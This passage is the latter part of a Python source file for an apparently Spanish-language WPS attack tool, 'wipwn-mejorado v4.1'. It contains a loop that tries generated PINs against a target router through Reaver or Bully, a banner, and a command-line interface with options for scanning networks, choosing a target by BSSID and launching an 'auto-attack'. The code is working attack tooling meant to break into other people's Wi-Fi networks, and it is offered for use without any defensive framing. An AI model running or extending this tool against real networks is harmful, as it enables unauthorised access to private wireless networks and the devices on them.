            nombre = info_pin['nombre']
            
            print(f"\n{Colores.CYAN}{'='*70}{Colores.RESET}")
            print(f"{Colores.NEGRITA}[{i}/{len(pines)}] Probando: {nombre}{Colores.RESET}")
            print(f"{Colores.AMARILLO}PIN: {pin}{Colores.RESET}")
            print(f"{Colores.CYAN}{'='*70}{Colores.RESET}\n")
            
            # Atacar según herramienta
            if herramienta == 'reaver':
                exito = self.atacar_con_reaver(pin)
            else:
                exito = self.atacar_con_bully(pin)
            
            if exito:
                print(f"\n{Colores.VERDE}{Colores.NEGRITA}[✓] ¡PIN CORRECTO ENCONTRADO!{Colores.RESET}")
                print(f"{Colores.VERDE}PIN: {pin}{Colores.RESET}")
                print(f"{Colores.VERDE}Algoritmo: {nombre}{Colores.RESET}\n")
                return
            
            time.sleep(1)
        
        if not self.detenido:
            print(f"\n{Colores.ROJO}[!] No se encontró el PIN correcto{Colores.RESET}")
            print(f"{Colores.AMARILLO}[*] Prueba con más algoritmos o verifica el objetivo{Colores.RESET}\n")

def banner():
    """Mostrar banner"""
    print(f"{Colores.CYAN}{Colores.NEGRITA}")
    print("""
╦ ╦╦╔═╗╦ ╦╔╗╔   ╔╦╗╔═╗ ╦╔═╗╦═╗╔═╗╔╦╗╔═╗
║║║║╠═╝║║║║║║───║║║║╣  ║║ ║╠╦╝╠═╣ ║║║ ║
╚╩╝╩╩  ╚╩╝╝╚╝   ╩ ╩╚═╝╚╝╚═╝╩╚═╩ ╩═╩╝╚═╝
    """)
    print(f"{Colores.RESET}")
    print(f"{Colores.VERDE}Generador de PINs WPS con Auto-Attack{Colores.RESET}")
    print(f"{Colores.AMARILLO}Versión 4.1 | 76 Algoritmos | Escaneo Automático{Colores.RESET}")
    print(f"{Colores.MAGENTA}100% Código Abierto y Auditable{Colores.RESET}")
    print(f"{Colores.CYAN}{'='*70}{Colores.RESET}\n")

def main():
    parser = argparse.ArgumentParser(
        description='wipwn-mejorado v4.1 - Generador de PINs WPS con Auto-Attack',
        formatter_class=argparse.RawDescriptionHelpFormatter,
        epilog="""
Ejemplos:
  %(prog)s -i wlan0 --escanear                    # Escanear redes WPS
  %(prog)s -i wlan0 --auto-attack                 # Escanear y atacar
  %(prog)s -b AA:BB:CC:DD:EE:FF --todos           # Generar todos los PINs
  %(prog)s -b AA:BB:CC:DD:EE:FF --algoritmo pin32 # Algoritmo específico
  %(prog)s --listar-algoritmos                    # Listar algoritmos
        """
    )
    
    parser.add_argument('-b', '--bssid', '--mac',
                        help='Dirección MAC objetivo (BSSID)')
    parser.add_argument('-a', '--algoritmo',
                        help='Algoritmo específico a usar')
    parser.add_argument('--todos',
                        action='store_true',
                        help='Generar PINs usando todos los algoritmos')
    parser.add_argument('--sin-estaticos',
                        action='store_true',
                        help='Excluir PINs estáticos')
    parser.add_argument('--listar-algoritmos',
                        action='store_true',
                        help='Listar todos los algoritmos disponibles')
    parser.add_argument('-o', '--salida',
                        help='Archivo de salida para PINs generados')
    parser.add_argument('-i', '--interfaz',
                        help='Interfaz de red (para auto-attack)')
    parser.add_argument('--auto-attack',
                        action='store_true',
                        help='Modo auto-attack con Reaver/Bully')
    parser.add_argument('-v', '--version',
                        action='version',
                        version='wipwn-mejorado v4.1.0')
    parser.add_argument('--escanear',
                        action='store_true',
                        help='Escanear redes WPS')
    parser.add_argument('-d', '--duracion',
                        type=int,
                        default=30,
                        help='Duración del escaneo en segundos (default: 30)')
    
    args = parser.parse_args()
    
    # Mostrar banner
    banner()
    
    generador = GeneradorPINWPS()
    
    # Listar algoritmos
    if args.listar_algoritmos:
        algos = generador.listar_algoritmos()
        print(f"{Colores.CYAN}{'='*70}{Colores.RESET}")
        print(f"{Colores.NEGRITA}Algoritmos Disponibles{Colores.RESET}")
        print(f"{Colores.CYAN}{'='*70}{Colores.RESET}\n")
        
        print(f"{Colores.VERDE}Algoritmos basados en MAC ({len(algos['basados_mac'])}): {Colores.RESET}")
        for i, (id_algo, nombre) in enumerate(algos['basados_mac'], 1):
            print(f"  {i:3d}. {id_algo:20s} - {nombre}")
        
        print(f"\n{Colores.AMARILLO}PINs estáticos ({len(algos['estaticos'])}):{ Colores.RESET}")
        for i, (id_algo, nombre) in enumerate(algos['estaticos'], 1):
            print(f"  {i:3d}. {id_algo:20s} - {nombre}")
        
        print(f"\n{Colores.CYAN}Total de algoritmos: {algos['total']}{Colores.RESET}")
        print(f"{Colores.CYAN}{'='*70}{Colores.RESET}\n")
        return 0
    
    # Modo escaneo o auto-attack
    if args.escanear or args.auto_attack:
        if not args.interfaz:
            parser.error('Se requiere interfaz (-i/--interfaz) para escanear')
        
        # Escanear redes WPS
        escaner = EscanerWPS(args.interfaz)
        redes = escaner.escanear(duracion=args.duracion)
        
        if not redes:
            print(f"{Colores.ROJO}[!] No se encontraron redes WPS{Colores.RESET}")
            return 1
        
        # Mostrar redes encontradas
        escaner.mostrar_redes()
        
        # Si es modo auto-attack, seleccionar red y atacar
        if args.auto_attack:
            red_seleccionada = escaner.seleccionar_red()
            
            if not red_seleccionada:
                print(f"{Colores.AMARILLO}[*] Operación cancelada{Colores.RESET}")
                return 0
            
            # Iniciar auto-attack con la red seleccionada
            print(f"{Colores.VERDE}[+] Iniciando auto-attack contra {red_seleccionada.essid}...{Colores.RESET}\n")
            ataque = AutoAttack(escaner.interfaz, red_seleccionada.bssid, generador)
            ataque.iniciar(sin_estaticos=args.sin_estaticos)
        
        return 0
    
    # Requerir MAC para generación de PINs
    if not args.bssid:
        parser.error('Se requiere dirección MAC (-b/--bssid) para generación de PINs')
    
    mac = args.bssid.upper()
    
    # Generar PINs
    if args.todos:
        resultados = generador.generar_todos(mac, incluir_estaticos=not args.sin_estaticos)
        
        print(f"{Colores.VERDE}[+] {len(resultados)} PINs candidatos generados para {mac}{Colores.RESET}\n")
        print(f"{'#':<5} {'Algoritmo':<30} {'PIN':<12} {'Tipo'}")
        print(f"{Colores.CYAN}{'='*70}{Colores.RESET}")
        
        for i, resultado in enumerate(resultados, 1):
            print(f"{i:<5} {resultado['nombre']:<30} {resultado['pin']:<12} {resultado['tipo']}")
        
        # Guardar en archivo si se solicita
        if args.salida:
            with open(args.salida, 'w') as f:
                f.write(f"# PINs WPS para {mac}\n")
                f.write(f"# Generado por wipwn-mejorado v4.1\n")
                f.write(f"# Total: {len(resultados)} PINs\n\n")
                for resultado in resultados:
                    if resultado['pin']:
                        f.write(f"{resultado['pin']}\n")
            print(f"\n{Colores.VERDE}[+] PINs guardados en: {args.salida}{Colores.RESET}")
    
    elif args.algoritmo:
        try:
            pin = generador.generar(args.algoritmo, mac)
            print(f"{Colores.VERDE}[+] {args.algoritmo}: {pin}{Colores.RESET}")
            
            if args.salida:
                with open(args.salida, 'w') as f:
                    f.write(f"{pin}\n")
                print(f"{Colores.VERDE}[+] PIN guardado en: {args.salida}{Colores.RESET}")
        except ValueError as e:
            print(f"{Colores.ROJO}[!] Error: {e}{Colores.RESET}")
            return 1
    else:
        parser.error('Se debe especificar --todos o --algoritmo')
    
    print()
    return 0

if __name__ == '__main__':
    try:
        sys.exit(main())
    except KeyboardInterrupt:
        print(f'\n\n{Colores.AMARILLO}[!] Interrumpido por el usuario{Colores.RESET}')
        sys.exit(1)
    except Exception as e:
        print(f'\n{Colores.ROJO}[!] Error: {e}{Colores.RESET}')
        sys.exit(1)
